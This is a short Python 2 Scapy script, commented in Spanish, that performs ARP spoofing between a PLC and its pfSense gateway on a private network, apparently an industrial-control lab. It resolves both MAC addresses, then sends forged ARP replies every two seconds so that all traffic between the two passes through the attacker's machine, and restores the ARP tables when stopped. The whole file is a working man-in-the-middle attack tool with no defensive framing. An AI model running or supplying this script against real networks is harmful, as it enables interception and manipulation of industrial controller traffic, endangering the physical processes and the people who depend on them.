#!/usr/bin/env python
# -*- coding: utf-8 -*-
from scapy.all import *
import time
import sys

# --- CONFIGURACION ---
victim_ip = "192.168.95.2"   # PLC
gateway_ip = "192.168.95.1"  # Router (pfSense)

# IMPORTANTE: Cambia "enp0s8" por el nombre real de tu tarjeta interna
# (Usa 'ip addr' para verificar si es enp0s8, eth1, etc.)
conf.iface = "enp0s8" 

def get_mac(ip):
    # Envia peticion ARP para pedir la MAC
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), timeout=2, verbose=False)
    if ans:
        return ans[0][1].src
    return None

def spoof(target_ip, spoof_ip, target_mac):
    # Envenena la tabla ARP
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    send(packet, verbose=False)

def restore(dest_ip, source_ip, dest_mac, source_mac):
    # Restaura la red a la normalidad al cerrar
    packet = ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_ip, hwsrc=source_mac)
    send(packet, count=4, verbose=False)

try:
    print "[*] Resolviendo MACs en " + conf.iface + "..."
    victim_mac = get_mac(victim_ip)
    gateway_mac = get_mac(gateway_ip)
    
    if not victim_mac or not gateway_mac:
        print "[-] ERROR: No se encontraron las MACs."
        print "    Haz un PING a las IPs primero para despertar la red."
        sys.exit()

    print "[+] MAC PLC: " + victim_mac
    print "[+] MAC Gateway: " + gateway_mac
    print "[*] INICIANDO ARP SPOOFING (Presiona CTRL+C para detener)..."

    while True:
        # Enganamos al PLC diciendole que somos el Router
        spoof(victim_ip, gateway_ip, victim_mac)
        # Enganamos al Router diciendole que somos el PLC
        spoof(gateway_ip, victim_ip, gateway_mac)
        time.sleep(2)

except KeyboardInterrupt:
    print "\n[*] Deteniendo ataque y restaurando red..."
    if victim_mac and gateway_mac:
        restore(victim_ip, gateway_ip, victim_mac, gateway_mac)
        restore(gateway_ip, victim_ip, gateway_mac, victim_mac)